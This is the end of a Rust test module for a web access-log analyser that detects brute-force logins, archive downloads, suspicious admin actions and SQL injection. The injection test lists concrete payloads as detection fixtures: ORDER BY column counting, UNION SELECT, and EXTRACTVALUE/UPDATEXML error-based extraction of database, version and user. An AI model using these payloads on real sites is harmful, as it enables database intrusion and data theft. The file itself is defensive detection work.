        let dash = parse_line(r#"shop.example:443 203.0.113.9 - - [15/Nov/2026:10:01:01 +0100] "GET /wp-admin/ HTTP/1.1" 200 51234 "-" "x""#).unwrap();
        let out = a.feed(&dash, "l");
        let l: Vec<_> = out.iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert_eq!(l.len(), 2);
        assert_eq!((l[0].success, l[0].count, l[0].service.as_str()), (false, 10, "wordpress"));
        assert!(l[1].success && l[1].user == "shop.example");
        // website redirects everything the same way (302, ~5450 bytes): a 302 on wp-login.php is then not a success
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        let x = parse_line(r#"91.92.93.9 - - [21/Nov/2026:01:49:09 +0100] "POST /xmlrpc.php HTTP/1.1" 302 5451 "-" "x""#).unwrap();
        let w = parse_line(r#"91.92.93.9 - - [21/Nov/2026:01:49:10 +0100] "POST /wp-login.php HTTP/1.1" 302 5450 "-" "x""#).unwrap();
        b.feed(&x, "www_at_access.log");
        b.feed(&w, "www_at_access.log");
        let l: Vec<_> = b.flush(true).into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert!(!l.is_empty() && l.iter().all(|l| !l.success), "{l:?}");
        // fresh analyzer (agent just restarted): a 302 with a rendered page is not a login either
        let mut c = Analyzer::new(Arc::new(RecentPhp::default()));
        let w = parse_line(r#"198.51.100.77 - - [27/Nov/2026:02:51:20 +0100] "POST /wp-login.php HTTP/2.0" 302 1383 "-" "x""#).unwrap();
        c.feed(&w, "www_at_access.log");
        let l: Vec<_> = c.flush(true).into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert!(!l.is_empty() && l.iter().all(|l| !l.success), "{l:?}");
        // short 302 without body but no dashboard afterwards (redirect plugin on a site without WordPress): attempt, not success
        let mut d = Analyzer::new(Arc::new(RecentPhp::default()));
        let w = parse_line(r#"198.51.100.78 - - [29/Nov/2026:02:51:20 +0100] "POST /wp-login.php HTTP/2.0" 302 0 "-" "x""#).unwrap();
        assert!(d.feed(&w, "l").is_empty());
        let l: Vec<_> = d.flush(true).into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert!(!l.is_empty() && l.iter().all(|l| !l.success), "{l:?}");
        // GET on wp-login.php (form) does not count
        let get = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /wp-login.php HTTP/1.1" 200 4000 "-" "x""#).unwrap();
        assert!(a.feed(&get, "l").is_empty() && !a.flush(true).iter().any(|o| matches!(o, Out::Login(_))));
    }

    #[test]
    fn log_open_refuses_fifo_and_symlinks_in_writable_dirs() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("weblog-open-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o777)).unwrap(); // writable by everyone
        let real = dir.join("real.log");
        std::fs::write(&real, "x\n").unwrap();
        assert!(open_log(real.to_str().unwrap()).is_some(), "regular file");
        let secret = std::env::temp_dir().join(format!("weblog-secret-{}", std::process::id()));
        std::fs::write(&secret, "secret\n").unwrap();
        let link = dir.join("access.log");
        std::os::unix::fs::symlink(&secret, &link).unwrap();
        assert!(open_log(link.to_str().unwrap()).is_none(), "symlink in a writable directory");
        let fifo = dir.join("fifo.log");
        let c = std::ffi::CString::new(fifo.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o644) }, 0);
        assert!(open_log(fifo.to_str().unwrap()).is_none(), "FIFO does not block and is rejected");
        std::fs::remove_dir_all(&dir).ok();
        std::fs::remove_file(&secret).ok();
    }

    #[test]
    fn tail_follows_rotation() {
        let dir = std::env::temp_dir().join(format!("weblog-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let p = dir.join("access.log");
        std::fs::write(&p, "old\n").unwrap();
        let mut t = Tail::open(p.to_str().unwrap()).unwrap();
        use std::io::Write;
        std::fs::OpenOptions::new().append(true).open(&p).unwrap().write_all(b"one\ntw").unwrap();
        assert_eq!(t.lines(), vec!["one"]);
        std::fs::OpenOptions::new().append(true).open(&p).unwrap().write_all(b"o\n\xff\xfe broken\n").unwrap();
        assert_eq!(t.lines().len(), 2);
        std::fs::rename(&p, dir.join("access.log.1")).unwrap();
        std::fs::write(&p, "new\n").unwrap();
        assert!(t.lines().is_empty()); // detects rotation …
        assert_eq!(t.lines(), vec!["new"]); // … and reads the new file from the start
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn new_archive_download_is_critical() {
        let recent = Arc::new(RecentPhp::default());
        recent.note("/var/www/shop/public/dump-2026.sql.gz", "php-fpm8.2");
        let mut a = Analyzer::new(recent.clone());
        let big = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /dump-2026.sql.gz HTTP/1.1" 200 52428800 "-" "x""#).unwrap();
        assert!(matches!(&a.feed(&big, "l")[..], [Out::Detect(d)] if d.rule == "web_archive_downloaded" && d.severity == "critical" && d.detail.contains("50 MB")));
        // small response (error page) or an old archive: not this rule
        let small = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /dump-2026.sql.gz HTTP/1.1" 200 900 "-" "x""#).unwrap();
        assert!(!a.feed(&small, "l").iter().any(|o| matches!(o, Out::Detect(d) if d.rule == "web_archive_downloaded")));
        let other = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /catalog-2025.zip HTTP/1.1" 200 52428800 "-" "x""#).unwrap();
        assert!(!a.feed(&other, "l").iter().any(|o| matches!(o, Out::Detect(d) if d.rule == "web_archive_downloaded")));
    }

    #[test]
    fn recent_php_persistence() {
        let r = RecentPhp::default();
        r.note("/var/www/a/x.php", "php-fpm");
        r.note("/etc/x.php", "vim"); // not a web directory
        let f = std::env::temp_dir().join(format!("recent-{}.json", std::process::id()));
        r.save(f.to_str().unwrap());
        let r2 = RecentPhp::default();
        r2.load(f.to_str().unwrap());
        assert!(r2.find("/x.php").is_some());
        assert!(r2.find("/etc/x.php").is_none());
        let _ = std::fs::remove_file(f);
    }

    #[test]
    fn backend_actions_per_application() {
        let line = |m: &str, t: &str, st: u16| parse_line(&format!(r#"shop.example:443 203.0.113.9 - - [27/Nov/2026:10:00:00 +0100] "{m} {t} HTTP/1.1" {st} 0 "-" "x""#)).unwrap();
        let a = |m: &str, t: &str, st: u16| backend_action(&line(m, t, st)).map(|x| (x.0, x.2));
        assert_eq!(a("POST", "/wp-admin/user-new.php", 302), Some(("web_admin_user_created", "WordPress")));
        assert_eq!(a("POST", "/wp-admin/user-new.php", 200), None, "form with errors");
        assert_eq!(a("GET", "/wp-admin/user-new.php", 200), None);
        assert_eq!(a("POST", "/wp-json/wp/v2/users", 201), Some(("web_admin_user_created", "WordPress")));
        assert_eq!(a("POST", "/wp-json/wp/v2/users", 401), None);
        assert_eq!(a("POST", "/wp-admin/update.php?action=upload-plugin", 200), Some(("web_code_uploaded", "WordPress")));
        assert_eq!(a("POST", "/wp-admin/theme-editor.php", 200), Some(("web_code_uploaded", "WordPress")));
        assert_eq!(a("GET", "/wp-admin/plugins.php?action=activate&plugin=x%2Fx.php&_wpnonce=1", 302), Some(("web_extension_enabled", "WordPress")));
        assert_eq!(a("GET", "/wp-admin/plugins.php?action=deactivate&plugin=x", 302), None);
        assert_eq!(a("POST", "/api/_action/extension/upload", 204), Some(("web_code_uploaded", "Shopware")));
        assert_eq!(a("POST", "/api/_action/extension/activate/plugin/SwagPayPal", 204), Some(("web_extension_enabled", "Shopware")));
        assert_eq!(a("POST", "/api/user", 204), Some(("web_admin_user_created", "Shopware")));
        assert_eq!(a("POST", "/api/search/user", 200), None);
        assert_eq!(a("POST", "/admin_x7k2/admin/user/save/key/abc/", 302), Some(("web_admin_user_created", "Magento")));
        assert_eq!(a("POST", "/admin_x7k2/theme/design_config/save/key/abc/", 302), Some(("web_skimmer_config", "Magento")));
        assert_eq!(a("POST", "/ocs/v2.php/cloud/users", 200), Some(("web_admin_user_created", "Nextcloud")));
        assert_eq!(a("POST", "/ocs/v2.php/cloud/users/bob/groups", 200), Some(("web_admin_user_created", "Nextcloud")));
        assert_eq!(a("POST", "/settings/apps/enable", 200), Some(("web_extension_enabled", "Nextcloud")));
        assert_eq!(a("GET", "/settings/apps", 200), None);
    }

    #[test]
    fn backend_action_after_brute_force_is_critical() {
        let mut an = Analyzer::new(Arc::new(RecentPhp::default()));
        let fail = parse_line(r#"shop.example:443 203.0.113.9 - - [27/Nov/2026:10:00:00 +0100] "POST /wp-login.php HTTP/1.1" 200 4000 "-" "x""#).unwrap();
        let add = parse_line(r#"shop.example:443 203.0.113.9 - - [27/Nov/2026:10:05:00 +0100] "POST /wp-admin/user-new.php HTTP/1.1" 302 0 "-" "x""#).unwrap();
        let other = parse_line(r#"shop.example:443 198.51.100.4 - - [27/Nov/2026:10:05:00 +0100] "POST /wp-admin/user-new.php HTTP/1.1" 302 0 "-" "x""#).unwrap();
        for _ in 0..6 {
            an.feed(&fail, "a.log");
        }
        let sev = |o: Vec<Out>| o.into_iter().find_map(|o| match o { Out::Detect(d) if d.rule == "web_admin_user_created" => Some((d.severity, d.title)), _ => None });
        let (s1, t1) = sev(an.feed(&add, "a.log")).unwrap();
        assert_eq!(s1, "critical");
        assert_eq!(t1, "WordPress: new user created on shop.example");
        assert_eq!(sev(an.feed(&other, "a.log")).unwrap().0, "high");
        assert!(sev(an.feed(&other, "a.log")).is_none(), "once per hour");
    }

    /// 0.9.14: an automated SQL injection through a numeric id in the path (column counting, UNION, error-based with
    /// EXTRACTVALUE/UPDATEXML) – spaces as %20 and as `+`; column counting and boolean probing are new, the rest was
    /// already recognised by 0.9.12 and stays so
    #[test]
    fn sqli_column_counting_and_probing() {
        for t in [
            "/mobile_item/4132%20ORDER%20BY%201--%20-",
            "/mobile_item/4132+ORDER+BY+1--+-",
            "/mobile_item/4132%20ORDER%20BY%2012%23",
            "/items/4132/4133%20order%20by%205--",
            "/mobile_item/4132/**/ORDER/**/BY/**/3--+-",
            "/item?id=4132%20ORDER%20BY%2010--%20-",
            "/item?id=4132+ORDER+BY+3%23",
            "/item?cat=2&id=4132%2BORDER%2BBY%2B7%2F*",
            "/mobile_item/4132%20AND%201%3D1--%20-",
            "/mobile_item/4132+OR+2=2--+-",
            "/item?id=1%20AND%201=1--",
            "/item?id=1+or+2%3D2%23",
            "/item?id=5%20AND%203=3/*",
        ] {
            let r = line(t, 200);
            assert_eq!(attack_pattern(&r), Some("sqli"), "{t}");
            assert_eq!(attack_pattern(&line(t, 500)), Some("sqli"), "{t} (any status)");
        }
        // what 0.9.12 missed
        assert_eq!(attack_pattern_0912(&line("/mobile_item/4132%20ORDER%20BY%201--%20-", 200)), None);
        // UNION and error-based: recognised by 0.9.12 already, unchanged
        for t in [
            "/mobile_item/-11%20UNION%20ALL%20SELECT%20NULL,NULL,CONCAT(0x7176,0x71)--%20-",
            "/mobile_item/-11+UNION+ALL+SELECT+NULL,NULL,NULL--+-",
            "/mobile_item/4132%20AND%20EXTRACTVALUE(5361,CONCAT(0x7e,(SELECT%20database()),0x7e))--%20-",
            "/mobile_item/4132+AND+EXTRACTVALUE(5361,CONCAT(0x7e,(SELECT+version()),0x7e))--+-",
            "/item?id=1%20AND%20UPDATEXML(1,CONCAT(0x7e,(SELECT%20user()),0x7e),1)",
            "/item?id=1+AND+updatexml(1,concat(0x7e,(select+user())),1)",
        ] {
            assert_eq!(attack_pattern_0912(&line(t, 200)), Some("sqli"), "0.9.12 reference: {t}");
            assert_eq!(attack_pattern(&line(t, 200)), Some("sqli"), "{t}");
        }
        // ordinary URLs and free text with `--`, `order`, numbers: no hit (no bare `--` rule)
        for t in [
            "/blog/2020--2021",
            "/?sort=name&order=asc",
            "/?q=M%C3%BCller%20--%20Schreinerei",
            "/?q=M%C3%BCller+--+Schreinerei",
            "/?order_by=3",
            "/?order_by=2--",
            "/shop?orderby=date&order=desc",
            "/docs/sql/order-by-clause",
            "/?q=sorted+by+1+--+best",
            "/?q=order+by+phone+--+call+us",
            "/?q=top+10+and+more",
            "/?q=1+and+2",
            "/?q=3+or+4=5",
            "/?id=10--20",
            "/?page=2&per_page=10",
            "/events/2026-12-08--2026-12-09",
            "/?q=Order+by+12+pm",
        ] {
            assert_eq!(attack_pattern(&line(t, 200)), None, "{t}");
        }
        assert_eq!(attack_pattern(&line(&format!("/?q=M{}ller+--+Schreinerei", '\u{fc}'), 200)), None);
    }

    #[test]
    fn discover_merges_sources_once() {
        let dir = std::env::temp_dir().join(format!("weblog-disc-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let p = |n: &str| dir.join(n).to_string_lossy().into_owned();
        for n in ["a.log", "b.log", "c_access_log"] {
            std::fs::write(p(n), "").unwrap();
        }
        std::os::unix::fs::symlink(p("a.log"), p("link.log")).unwrap();
        let found = servers::Found {
            servers: vec![servers::Server { name: "apache".into(), logs: vec![p("link.log"), p("c_access_log"), p("missing.log")], ..Default::default() }],
            sites: vec![],
        };
        let (logs, srv) = discover_from(&[p("a.log"), p("not-yet.log")], &[p("b.log")], &found);
        assert_eq!(logs, vec![p("a.log"), p("b.log"), p("c_access_log")], "manual first, the same file once, only existing files");
        assert_eq!(srv[0].logs, vec![p("a.log"), p("c_access_log")], "server logs renamed to the path kept");
        let st = status_of(&srv, |l| logs.iter().any(|x| x == l), logs.len(), 2);
        assert_eq!((st.logs, st.manual, st.servers[0].logs), (3, 2, 2));
        // cap
        let many: Vec<String> = (0..MAX_LOGS + 5).map(|i| {
            let f = p(&format!("m{i}.log"));
            std::fs::write(&f, "").unwrap();
            f
        }).collect();
        let (logs, srv) = discover_from(&many, &[], &found);
        assert_eq!(logs.len(), MAX_LOGS);
        assert!(srv[0].logs.is_empty(), "no room left");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn probe_manual_log_and_gone_tail() {
        let dir = std::env::temp_dir().join(format!("weblog-probe-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("access_log");
        std::fs::write(&f, format!("{COMBINED}\nnot a log line\n{COMBINED}\n")).unwrap();
        assert_eq!(probe_log(f.to_str().unwrap()), Ok((2, 3)));
        assert!(probe_log("logs/access_log").is_err(), "relative");
        assert!(probe_log("/proc/self/status").is_err());
        assert!(probe_log(dir.join("nope").to_str().unwrap()).is_err());
        assert!(probe_log(dir.to_str().unwrap()).is_err(), "folder");
        let mut t = Tail::open(f.to_str().unwrap()).unwrap();
        assert!(t.lines().is_empty() && !t.gone);
        std::fs::remove_file(&f).unwrap();
        assert!(t.lines().is_empty() && t.gone, "log removed → look again");
        std::fs::remove_dir_all(&dir).ok();
    }
}
